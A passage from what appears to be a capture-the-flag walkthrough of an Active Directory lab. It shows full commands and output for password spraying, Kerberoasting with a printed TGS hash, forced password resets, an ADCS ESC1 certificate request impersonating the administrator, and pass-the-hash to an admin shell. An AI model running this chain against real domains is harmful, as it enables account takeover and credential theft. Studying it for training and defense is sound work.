1g 0:00:00:01 DONE (2026-12-08 12:57) 0.7407g/s 687786p/s 687786c/s 687786C/s hurley06..huitar
Use the "--show --format=PDF" options to display all of the cracked passwords reliably
Session completed.

┌──(k㉿kali)-[~/welcome]
└─
```

we got the password,open `Welcome Start Guide.pdf` , and input the password when asked\
inside the pdf we found a default password procedure.save that for later\
![](/images/blog-ul-meu/static/Pasted%20image%2020261208130222.png)\
Now we need to find some users to password spray.\
we will enumerate with nxc smb

```bash
┌──(k㉿kali)-[~/welcome]
└─ nxc smb WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users
SMB         10.0.19.221     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.221     445    DC01             [+] WELCOME.local\e.hills:Il0vemyj0b2025!
SMB         10.0.19.221     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.0.19.221     445    DC01             Administrator                 2025-09-13 16:24:04 0       Built-in account for administering the computer/domain
SMB         10.0.19.221     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.0.19.221     445    DC01             krbtgt                        2025-09-13 16:40:39 0       Key Distribution Center Service Account
SMB         10.0.19.221     445    DC01             e.hills                       2025-09-13 20:41:15 0
SMB         10.0.19.221     445    DC01             j.crickets                    2025-09-13 20:43:53 0
SMB         10.0.19.221     445    DC01             e.blanch                      2025-09-13 20:49:13 0
SMB         10.0.19.221     445    DC01             i.park                        2025-09-14 04:23:03 0       IT Intern
SMB         10.0.19.221     445    DC01             j.johnson                     2025-09-13 20:58:15 0
SMB         10.0.19.221     445    DC01             a.harris                      2025-09-13 20:59:13 0
SMB         10.0.19.221     445    DC01             svc_ca                        2025-09-14 00:19:35 0
SMB         10.0.19.221     445    DC01             svc_web                       2025-09-13 21:40:40 0       Web Server in Progress
SMB         10.0.19.221     445    DC01             [*] Enumerated 11 local users: WELCOME
```

save the users in a user.txt

```bash
Administrator
Guest
krbtgt
e.hills
j.crickets
e.blanch
i.park
j.johnson
a.harris
svc_ca
svc_web

```

now lets password spray

```bash

┌──(k㉿kali)-[~/welcome]
└─ nxc smb WELCOME.local -u users.txt -p 'PASS_FROM_PDF' --continue-on-success
SMB         10.0.19.221     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\Administrator:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\Guest:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\krbtgt;[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\e.hills:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\j.crickets:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\e.blanch:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\i.park:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [-] WELCOME.local\j.johnson:[REDACTED] STATUS_LOGON_FAILURE
SMB         10.0.19.221     445    DC01             [+] WELCOME.local\a.harris:[REDACTED]
SMB         10.0.19.221     445    DC01             [-] Connection Error: Error occurs while reading from remote(104)
SMB         10.0.19.221     445    DC01             [-] Broken Pipe Error while attempting to login
```

a.harris return a success , lets run ldap bloodhound to interrogate it

```bash
┌──(k㉿kali)-[~/welcome]
└─ nxc ldap 10.0.19.221 -u 'a.harris' -p 'pass_from_pdf' --bloodhound --collection All --dns-server 10.0.19.221
LDAP        10.0.19.221     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never)
LDAP        10.0.19.221     389    DC01             [+] WELCOME.local\a.harris:Welcome2025!@
LDAP        10.0.19.221     389    DC01             Resolved collection methods: rdp, psremote, acl, group, objectprops, dcom, session, localadmin, trusts, container
LDAP        10.0.19.221     389    DC01             Done in 0M 46S
LDAP        10.0.19.221     389    DC01             Compressing output into /home/k/.nxc/logs/DC01_10.0.19.221_2026-12-08_130604_bloodhound.zip
```

bloodhound returns that a.harris has GenericAll over i.park, lets try to kerberoast it with [targetKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)

```bash
┌──(k㉿kali)-[~/targetedKerberoast]
└─ python3 targetedKerberoast.py -d WELCOME.local --dc-ip 10.0.19.221 -u 'a.harris' -p 'Welcome2025!@'
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (i.park)
$krb5tgs$23$*i.park$WELCOME.LOCAL$WELCOME.local/i.park*$3bee96be5df69543c7243858cbdc86fc$c4a55a570961af52f9fe49cbf2aab0368b1df5a8352ebce8a48a4a914445d8dc811780d9c081fca811efb8862a1d74ab3a4513e789fd7c54ec9cebf4959ddac48128fc42fb19013f6d25805d2028a4592e16b252cc4c41ddd469be575cd2554f8736bc967576a4d9854dab6c79e6bd6cef074d12b7ffcc8a4794c8e3dec893188bb13d5d3500797218b6cf6904c8d965679f483c049cb852fa042167abdc5295acc514db5146f0af2af0800907fc8573fa9d3f0a741d170f377e12fd4346cdd3f461ae9dc44b41fd5c11527b819923308862d3d45d2b270f10f3872f33a71296aad6323e3611677bbfb65ceac3ce292fa9d74cf452eb5d7969159e8857f5da440f4ac73acdd54b6aaaeae6c18a6bf9b790d3d90e801e38c6274b9701f3fe6c195dc654d6cfddad6965435ce93831e81b8c48044f7e3e254a87a63c902b972c8c159638b7a1d2ee63e92e59fe5c1e674f341cd4b9f643d80255309b0807e9f4fbffa8573fedd4a835d98481f361348f95b71084d54f633a0be2b7dfb938efb88df11981bd148e0a4dfb6e8f44ca553ec4f7149a5a194ee1fdd6f870d8efc1569a761579d561bfbb27f840b82b16e3b32cfb4d9e024043c12fe0e5c135733ad8c779f0cb23807b33d836c9e1a748d6f002efb3bab0740a70bdd330d2a3a927c761cdddd8a03522cf4c19320f4ca12d2113fa6a371da40ef609ceaf0249737744aac82dde1ce8fb3711b82b2bb732e0d35e8e2b34907904e636d239e3141ff09ebae91896fcb02a04a288e2ccac7fae9dd4051167f412c3c080937a22c46208aab0ccfb7ec5885ec6b443f098197333c037a0393ce1b1a6978adf0c0f187bdf2d71b0961b9e367e5b71ac2013990560f604b428aa31f92969885992ab6a41dff46b560a9f5856c192ad75e492900c70ff7e45264ded60cb0c8f5b2502669aa93f9073d6f044f4e82b61082c8501b2b3bb96c38a233cace11e3b343f6ed6d52ff37a26784552b3c821e5f281644bcda509b56f4ee2bc28179de5b7a3e2899a8ac553da92ad89c9d981f475d60967425d3d888ea5ab4c15013a039798a67f4d9480331276c344449fb91379ca5c190c6b88e929413abd0b48af04341a91e90f961255ccfed5cf069d3adda0a551a2dede2b8f12496e2e13d24d005f1b0754a7329ffd51e5812f1acda06e58107b904559727958c60a1a1984fe4c5915b491cdd0fe2eca9ec185a9ad937b3c8e29e9e7f9331b3d6448846362e70038d759e7cc60b5de1481ec86ea76fba981478191e5d61c1c2d3356e4bf444241543aa5c6c85f6730caa5c74042ceef29df7ad81689cd8e307fe7f935907614cc3aa98de8a8fd37867e5327751a75ccb6751ce71d59c7e0bd19b6ef4bc5964bc40657ce858efa1efab12e3b973af79e08ef31c1e6be4ccb2202cff37525ffd1f37c92e0a971ab585abe5c595ad36e231f8dcf966899f8fb8ab780bb6efe0a
```

save this to a hash.txt file and we will crack it with john again

```bash


┌──(k㉿kali)-[~/targetedKerberoast]
└─ cd ..

┌──(k㉿kali)-[~]
└─ cd welcome

┌──(k㉿kali)-[~/welcome]
└─ nano hash.txt

┌──(k㉿kali)-[~/welcome]
└─ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:02 DONE (2026-12-08 13:19) 0g/s 5392Kp/s 5392Kc/s 5392KC/s !!12Honey..*7¡Vamos!
Session completed.

┌──(k㉿kali)-[~/welcome]
└─
```

this dosent work\
since we have genericAll over i.park lets reset its password

```bash
┌──(k㉿kali)-[~/welcome]
└─ net rpc password 'i.park' 'newPASS213123' -U
'WELCOME.local/a.harris%Welcome2025!@' -S 10.0.19.221

┌──(k㉿kali)-[~/welcome]
└─
```

no output, maybe it worked\
now to try to reset svc\_ca password using the i.park account , since we have the edge ForceChangePassword on bloodhound.\
lets try to list the shares on this account to test

```bash
┌──(k㉿kali)-[~/welcome]
└─ nxc smb WELCOME.local -u 'svc_ca' -p 'newPASS213123' --shares
SMB         10.0.19.221     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.0.19.221     445    DC01             [+] WELCOME.local\svc_ca:newPASS213123
SMB         10.0.19.221     445    DC01             [*] Enumerated shares
SMB         10.0.19.221     445    DC01             Share           Permissions     Remark
SMB         10.0.19.221     445    DC01             -----           -----------     ------
SMB         10.0.19.221     445    DC01             ADMIN$                          Remote Admin
SMB         10.0.19.221     445    DC01             C$                              Default share
SMB         10.0.19.221     445    DC01             Human Resources READ
SMB         10.0.19.221     445    DC01             IPC$            READ            Remote IPC
SMB         10.0.19.221     445    DC01             NETLOGON        READ            Logon server share
SMB         10.0.19.221     445    DC01             SYSVOL          READ            Logon server share

┌──(k㉿kali)-[~/welcome]
└─
```

and it worked good

we will interogate the AD CS to search for templates of vulnerable certificates.

```bash
┌──(k㉿kali)-[~/welcome]
└─ certipy-ad find -u 'svc_ca@WELCOME.local' -p 'newPASS213123' -dc-ip 10.0.19.221 -vulnerable -stdout
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 34 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 12 enabled certificate templates
[*] Finding issuance policies
[*] Found 17 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'WELCOME-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'WELCOME-CA'
[*] Checking web enrollment for CA 'WELCOME-CA' @ 'DC01.WELCOME.local'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : WELCOME-CA
    DNS Name                            : DC01.WELCOME.local
    Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
    Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
    Certificate Validity Start          : 2025-09-13 16:39:33+00:00
    Certificate Validity End            : 2030-09-13 16:49:33+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : WELCOME.LOCAL\Administrators
      Access Rights
        ManageCa                        : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        ManageCertificates              : WELCOME.LOCAL\Administrators
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Enroll                          : WELCOME.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : Welcome-Template
    Display Name                        : Welcome-Template
    Certificate Authorities             : WELCOME-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : PublishToDs
    Extended Key Usage                  : Server Authentication
                                          Client Authentication
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-09-14T03:12:52+00:00
    Template Last Modified              : 2025-10-30T02:19:35+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : WELCOME.LOCAL\svc ca
                                          WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : WELCOME.LOCAL\Administrator
        Full Control Principals         : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Owner Principals          : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
        Write Property Enroll           : WELCOME.LOCAL\Domain Admins
                                          WELCOME.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.

┌──(k㉿kali)-[~/welcome]
└─
```

and we found ESC1 on Welcome-Template\
first we need to get the admin --sid using that

```bash
nxc smb WELCOME.local -u 'svc_ca' -p 'newPASS213123' --sid
```

after that we can request a admin certificate using

```bash
certipy-ad req -u 'svc_ca@WELCOME.local' -p 'newPASS213123' -dc-ip 10.0.19.221 -target 'DC01.WELCOME.local' -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@WELCOME.local' -sid 'your_SID'
```

after that use the certificate to get the hash for admin

```bash
┌──(k㉿kali)-[~/welcome]
└─ certipy-ad auth -pfx 'administrator.pfx' -dc-ip 10.0.19.221
Certipy v5.0.4 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@WELCOME.local'
[*]     SAN URL SID: 'SID_ADMINISTRATOR'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': [redacted]
```

now pass the hash with:

```
evil-winrm -i 10.0.19.221 -u 'Administrator' -H '[the hash we got ]'
```

this will give us a shell as admin and we can get the shell from Desktop\root.txt
